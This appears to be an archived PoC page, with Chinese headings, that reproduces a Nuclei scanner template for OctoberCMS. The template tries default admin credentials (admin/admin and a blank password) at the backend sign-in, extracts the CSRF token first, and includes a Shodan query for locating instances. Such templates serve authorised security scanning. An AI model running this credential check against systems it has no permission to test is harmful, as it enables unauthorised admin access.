---
title: 'octobercms-default-login: OctoberCMS - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: octobercms
product: OctoberCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/octobercms/octobercms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BnJTVR5zFs_-3JcxwIKFeQRa-JMiygk8U2fYtvhbJJCdCvhfhD7gkEjAWPt6ZNQs6cOzIT5YmTuzHElSvP4YFbayuSqulDwU26h3LJc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/octobercms/octobercms-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/octobercms/octobercms-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=f11ee35dbc6893e30d7dc999b451cc5777088c76+34
- https://octobercms.com/forum/post/is-there-a-default-admin-user-password-and-name
- https://octobercms.com/docs/console/commands
- https://octobercms.com/forum/post/how-to-reset-my-admin-passwd
- https://stackoverflow.com/questions/45815952/octobercms-how-to-open-admin-login-page
---

# octobercms-default-login: OctoberCMS - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BnJTVR5zFs_-3JcxwIKFeQRa-JMiygk8U2fYtvhbJJCdCvhfhD7gkEjAWPt6ZNQs6cOzIT5YmTuzHElSvP4YFbayuSqulDwU26h3LJc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OctoberCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OctoberCMS default admin credentials were discovered.

## PoC

```yaml
id: octobercms-default-login

info:
  name: OctoberCMS - Default Admin Discovery
  author: princechaddha
  severity: high
  description: OctoberCMS default admin credentials were discovered.
  reference:
    - https://github.com/octobercms/october
    - https://octobercms.com/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:octobercms:october:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    shodan-query: http.component:"October CMS"
    product: october
    vendor: octobercms
  tags: octobercms,default-login,oss,vuln

http:
  - raw:
      - |
        GET /backend/backend/auth/signin HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
      - |
        POST /backend/backend/auth/signin HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded

        _token={{token}}&postback=1&login={{username}}&password={{password}}

    attack: clusterbomb
    payloads:
      username:
        - admin
      password:
        - admin
        - ""

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "october_session="
          - "admin_auth="
        condition: and

      - type: status
        status:
          - 302

    extractors:
      - type: regex
        part: body
        name: token
        internal: true
        group: 1
        regex:
          - 'meta name="csrf\-token" content="([A-Za-z0-9]+)">'
# digest: 490a004630440220375a14905eae071a9efb6a1807d7ecc01b02edc26d0991e4e1b7b8ede5c2da24022037854dd4dd85077437bd121f87aca2ec8206f1e8effd951fe7d0cdc2928ca716:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_octobercms-default-login-octobercms-default-admin-discovery.yaml`](../../pocs/2025/2025_octobercms-default-login-octobercms-default-admin-discovery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/octobercms/octobercms-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/octobercms/octobercms-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=f11ee35dbc6893e30d7dc999b451cc5777088c76+34
- https://octobercms.com/forum/post/is-there-a-default-admin-user-password-and-name
- https://octobercms.com/docs/console/commands
- https://octobercms.com/forum/post/how-to-reset-my-admin-passwd
- https://stackoverflow.com/questions/45815952/octobercms-how-to-open-admin-login-page
